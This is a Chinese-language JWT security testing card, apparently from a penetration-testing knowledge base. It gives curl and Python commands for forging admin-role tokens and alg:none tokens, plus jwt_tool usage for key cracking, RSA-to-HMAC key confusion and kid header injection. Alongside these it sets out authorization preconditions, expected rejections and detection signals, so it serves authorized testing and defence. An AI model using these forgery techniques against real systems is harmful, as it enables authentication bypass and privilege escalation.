# JWT 手动测试与签名校验（R-WEB-42，含 R-KALI-051 补写）

- 服务：HTTP/API 鉴权端点 ｜ 端口：`<PORT>` ｜ 动作：获取、解码、篡改与验证 JWT，检查签名与角色校验 ｜ 工具：`curl`、`jq`、Python `PyJWT`、`jwt_tool` ｜ 适用系统与版本：curl 8.x、PyJWT 2.15.1、Python 3.14、jwt_tool v2.3.0（Linux） ｜ 前提：获得授权；拥有测试账号和签发的 JWT；不测试第三方真实令牌；`-X k` 需目标公钥、`-C` 只在离线字典验证时使用 ｜ 占位符：`<TARGET_IP>`、`<PORT>`、`<TOKEN>`、`<PAYLOAD_B64>`、`<WORDLIST>`、`<PUBKEY>`、`<PAYLOAD_FILE>` ｜ 证据状态：靶场实测（既有卡）/文档核对（R-KALI-051 补写；原 R-WEB-42 段落保留原靶场实测）

## 获取令牌与不安全解码

`curl -sS "http://<TARGET_IP>:<PORT>/jwt/token?user=alice&role=user"`
条件：需要获取测试账号的 JWT 并观察响应结构时使用。
作用：返回 JSON 中的 token 字段为 HS256 测试令牌；请求参数只使用授权测试账号，不填入真实用户凭据。
`curl -sS -H "Authorization: Bearer <TOKEN>" "http://<TARGET_IP>:<PORT>/jwt/verify"`
条件：已获得测试令牌并需要确认签名与声明校验通过的基线响应时使用。
作用：正常令牌返回 `valid: true` 与 claims（包含 `sub`、`role`、`exp`），可作为后续篡改对照。
`python3 -c 'import sys,jwt; print(jwt.decode(sys.argv[1], options={"verify_signature": False}))' "<TOKEN>"`
条件：已获得令牌并需要在不验证签名的情况下查看头部和声明结构时使用。
作用：`verify_signature=False` 只解码不验签；本地打印 claims 字典，用于识别 `role`、`sub`、`exp` 等字段所属上下文。

## 篡改与算法分支

`python3 -c 'import sys,json,base64; t=sys.argv[1]; h,p,s=t.split("."); d=json.loads(base64.urlsafe_b64decode(p+"="*(-len(p)%4))); d["role"]="admin"; np=base64.urlsafe_b64encode(json.dumps(d,separators=(",",":")).encode()).rstrip(b"=").decode(); print(h+"."+np+"."+s)' "<TOKEN>" > tampered.jwt`
条件：需要保留原签名、仅修改声明并验证服务端是否真正校验签名时使用。
作用：把 `role` 改为 `admin` 后重新 base64url 编码并保留原签名，生成篡改令牌；签名不变，因此正确实现应拒绝。
`curl -sS -H "Authorization: Bearer $(cat tampered.jwt)" "http://<TARGET_IP>:<PORT>/jwt/admin" -w ' code=%{http_code}\n'`
条件：已构造篡改令牌并请求受保护的管理端点时使用。
作用：本地返回 401 与 `invalid_error=InvalidSignatureError`，说明服务端拒绝未签名变更；若返回 200 则需立即记录为签名校验缺失。
`python3 -c 'import base64,json; h=base64.urlsafe_b64encode(b"{\"alg\":\"none\",\"typ\":\"JWT\"}").rstrip(b"=").decode(); p="<PAYLOAD_B64>"; print(h+"."+p+".")' > none.jwt`
条件：需要验证服务端是否接受 `alg: none` 无签名令牌时使用；`<PAYLOAD_B64>` 取原令牌的 payload 段。
作用：生成无签名令牌；本地请求返回 401 与 `InvalidAlgorithmError: The specified alg value is not allowed`，说明算法白名单生效。
`curl -sS -H "Authorization: Bearer $(cat none.jwt)" "http://<TARGET_IP>:<PORT>/jwt/verify" -w ' code=%{http_code}\n'`
条件：已生成 `alg: none` 令牌并需要验证服务端算法处理时使用。
作用：观察响应是否为拒绝或接受；只记录校验行为，不尝试对非授权服务进行利用。

## 预期输出与失败分支

- 本地正常令牌的 `/jwt/verify` 返回 `{"claims":{"exp":...,"role":"user","sub":"alice"},"valid":true}`；`role=user` 访问 `/jwt/admin` 返回 403 `forbidden`；篡改 role 保留原签名返回 401 `InvalidSignatureError`；`alg: none` 返回 401 `InvalidAlgorithmError`。
- 常见失败包括令牌过期、时钟偏差、缺少 `Authorization` 头、Bearer 格式错误、claims 字段名不同、响应不回显错误类型；JWT 库版本不同也可能导致错误文本差异，应记录状态码与响应体。
- 解码不验签只能用于结构分析，不能作为绕过或提权的证据；只有实际请求受保护端点并观察到越权结果，才可确认鉴权缺陷。
- `jwt_tool` 等辅助工具在本地环境未安装，相关命令按文档核对；无签名/密钥混淆等密码学测试需在授权范围且明确失败分支后记录。

## 对应检测观测

- API 网关或应用日志出现对 `/jwt/verify`、`/jwt/admin` 的请求、篡改令牌、`alg: none`、401/403 响应以及重复失败记录。
- 安全监控可对异常 JWT 头（`alg:none`、未知算法）、签名校验失败、同一用户角色声明变更和短时间多令牌探测告警。
- 若令牌被用于越权，认证日志会显示用户 ID 与声明角色不一致、敏感端点访问和响应状态变化；保留原始请求与响应用于复核。

## jwt_tool 模式与算法测试（R-KALI-051 补写）

`jwt_tool <TOKEN> -M pb`
条件：需要对授权令牌跑一遍内置 playbook（解码、常见缺陷与声明检查）时使用。
作用：`-M` 选扫描模式，`pb` 为 playbook、`er` 强制错误、`cc` 常见声明注入、`at` 全部；不带 `-M` 时只做基础解码/展示。
`jwt_tool <TOKEN> -C -d <WORDLIST>`
条件：需要在离线字典中验证 HS256 密钥强度时使用。
作用：`-C` 启动 HMAC 字典破解，`-d` 指定字典；不给 `-d` 时使用自带的 `jwt-common.txt`，未命中会打印 `Key not in dictionary`。
`jwt_tool <TOKEN> -X a`
条件：需要生成 `alg:none` 的多种大小写变体、验证服务端算法白名单时使用。
作用：`-X a` 输出 `none/None/NONE/nOnE` 四种无签名令牌；只在未修补实现上有效，正确实现应拒绝。
`jwt_tool <TOKEN> -X k -pk <PUBKEY>`
条件：已知目标使用 RS256 且拿到授权测试的公钥、需要验证 RSA→HMAC 密钥混淆时使用。
作用：`-X k` 用公钥 PEM 作为 HMAC 密钥重签，生成 “RSA Key Confusion” 令牌；缺少 `-pk` 会报 `No Public Key provided (-pk)` 并打印用法。
`jwt_tool <TOKEN> -I -hc kid -hv <PAYLOAD_FILE>`
条件：需要测试 `kid` 头注入（路径穿越、SQLi 等载荷）时使用。
作用：`-I` 开启声明注入，`-hc kid` 指定头声明、`-hv` 提供载荷文件；工具会替换 `kid` 并按载荷重新生成令牌，响应需另行请求目标验证。

## 参数核对与勘误（R-KALI-051）

- jwt_tool 的 `-M` 不是“方法”：它是扫描模式（`pb` playbook、`er` force errors、`cc` common claims、`at` all tests）；不带子命令时仅解码展示。原卡把 jwt_tool 当作未安装的辅助工具，补写给出可核对的具体模式。
- `-X` 的漏洞字母（源码 `runExploits`）：`a` alg:none、`n` 空签名、`b` 空口令签名、`p` Psychic Signature（CVE-2022-21449）、`i` 注入 JWKS、`s` 伪造 jku、`k` RSA 密钥混淆（需 `-pk`）。`kid` 注入不在字母里：`runExploits` 执行时会自动附加 kid 空值/路径遍历/SQLi 测试，也可用 `-I -hc kid -hv <PAYLOAD_FILE>` 自定义。
- 其他参数：`-C` 破解需 `-d`（默认 jwt-common.txt）；`-V` 验证需 `-pk` 或 `-jw`；`-S` 签名需 `-pr`/`-kf`；`-T` 交互式篡改；`-t`/`-r`/`-rc`/`-rh`/`-pd` 用于把生成令牌发到目标；`-rt` 限速；`-b` 只输出令牌。
- 版本与来源：上游 README 标注 v2.3.0；本次按 `ticarpi/jwt_tool` master `3bc7407c` 源码核对。原卡实测环境没有安装 jwt_tool，因此本段命令全部标 `文档核对`，与 PyJWT/curl 的手工流程互为对照，不能替代实际目标验证。

## 补写失败分支与检测观测（R-KALI-051）

- `-X k` 没给 `-pk`：直接打印 `No Public Key provided (-pk)` 与用法退出，不会生成令牌；先用授权方式取得公钥 PEM。
- `-C` 未命中：打印 `Key not in dictionary`；换更大字典或按目标口令策略生成变体，不要在未授权目标上跑在线爆破。
- `alg:none` 被拒：返回 401/`InvalidAlgorithmError` 属正确实现；只有服务端实际接受并放行受保护端点才算缺陷，不能凭生成成功下结论。
- `-I -hc kid -hv` 载荷文件路径错误：工具读不到文件会报错或空注入；先确认文件存在、每行一个载荷。
- `-T` 进入交互式篡改时需要人工输入，脚本化场景改用 `-I`/`-S`/`-X` 的非交互参数。
- 检测观测：jwt_tool 生成 `alg:none`、密钥混淆、kid 注入等异常头，一旦发到目标会在 API 网关/应用日志留下 `alg` 异常、签名失败与 401/403；`-C` 离线破解不产生目标流量，但会消耗本机 CPU，且字典命中意味着密钥强度不足。

## 来源与许可

- 项目自行补写，MIT 许可；在 Kali GNU/Linux Rolling（WSL2）本地授权隔离靶场用 curl 与 PyJWT 2.15.1 实测正常校验、篡改签名、`alg: none` 与角色端点；`jwt_tool` 缺失，相关替代流程按文档核对；相关机制见 [JWT安全集成](../../JWT安全集成/README.md)。
- 补写来源（R-KALI-051）：上游 `ticarpi/jwt_tool` master 提交 `3bc7407cf2222d6a821dcc19c776e5a1b1cb9a9b` 的 `jwt_tool.py`（argparse 选项表、`runExploits` 的 `-X` 字母分支、kid 注入段）与 `README.md`（v2.3.0、`-X a`/`-I -hc kid -hv` 示例）；取得 2026-12-31 UTC；仅静态核对，未运行 jwt_tool、未向任何目标发包；jwt_tool 为 GPL-3.0，项目补写部分采用 MIT。
